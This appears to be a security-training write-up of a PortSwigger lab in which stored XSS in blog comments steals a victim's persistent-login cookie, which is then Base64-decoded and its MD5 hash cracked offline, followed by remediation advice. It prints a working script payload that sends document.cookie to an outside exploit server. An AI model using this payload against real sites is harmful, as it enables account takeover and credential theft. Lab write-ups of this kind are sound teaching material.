# Offline password cracking

**Category:** Authentication
**Level:** Practitioner
**Mechanism:** Stored XSS → persistent cookie theft → offline MD5 cracking

**Lab URL:** https://portswigger.net/web-security/authentication/other-mechanisms/lab-offline-password-cracking

---

## Vulnerability

The application stores a Base64-encoded username and MD5 password hash in the `stay-logged-in` cookie. Base64 is encoding, not encryption, and MD5 is fast to crack offline. A stored XSS vulnerability in blog comments lets an attacker steal Carlos''s cookie, decode it, crack the hash, and log in as him.

## Reconnaissance & Exploitation

I logged in as `wiener` with **Stay logged in** enabled and inspected the login response. The persistent cookie decoded to the username and an MD5 hash:

```http
HTTP/2 302 Found
Location: /my-account?id=wiener
Set-Cookie: stay-logged-in=<Base64 value>; Expires=<date>
```

Decoding my cookie in Burp Decoder produced:

```text
wiener:51dc30ddc473d43a6011e9ebba6ca770
```

The hash matched the MD5 hash of my password, `peter`, confirming the cookie format.

I tested the blog comment functionality with `<script>alert(1)</script>`; the script executed when the comment was rendered. I then posted a payload that sent the current page''s cookies to my exploit server:

```html
<script>document.location=''//exploit-0af7001b0495a13d81e3a1fa0135000f.exploit-server.net/''+document.cookie</script>
```

The exploit server access log recorded a request from the victim browser containing Carlos''s `stay-logged-in` cookie:

```text
GET /secret=<redacted>;%20stay-logged-in=Y2FybG9zOjI2MzIzYzE2ZDVmNGRhYmZmM2JiMTM2ZjI0NjBhOTQz HTTP/1.1
User-Agent: ... (Victim)
```

I decoded the cookie value from Base64:

```text
carlos:26323c16d5f4dabff3bb136f2460a943
```

The MD5 hash corresponded to `onceuponatime`. I logged in as Carlos with that password and deleted his account from the **My account** page. The lab displayed **“Congratulations, you solved the lab!”**

## Impact

An attacker can exploit stored XSS to steal persistent-login cookies, crack weak password hashes offline, and take over user accounts. Because cracking happens offline, the application''s login rate limits do not slow the attack.

## Remediation

- Prevent stored XSS with context-aware output encoding and safe HTML sanitization.
- Set session cookies to `HttpOnly`, `Secure`, and an appropriate `SameSite` value. `HttpOnly` prevents JavaScript from reading cookies, but does not replace fixing XSS.
- Do not place password hashes in client-side cookies. Use random, revocable persistent-login tokens and validate them server-side.
- Store passwords using a salted, adaptive password-hashing algorithm such as Argon2id, scrypt, or bcrypt; do not use MD5.

## References

- **OWASP:** A07:2021 Identification and Authentication Failures
- **CWE:** CWE-79 (Improper Neutralization of Input During Web Page Generation); CWE-328 (Use of Weak Hash)

## Notes

- The cookie is Base64-encoded, not encrypted; decoding it reveals the username and password hash.
- The victim callback was identified by the `(Victim)` user-agent in the exploit server access log.
- PortSwigger''s lab note recommends cracking hashes offline rather than submitting real users'' password hashes to public search engines.

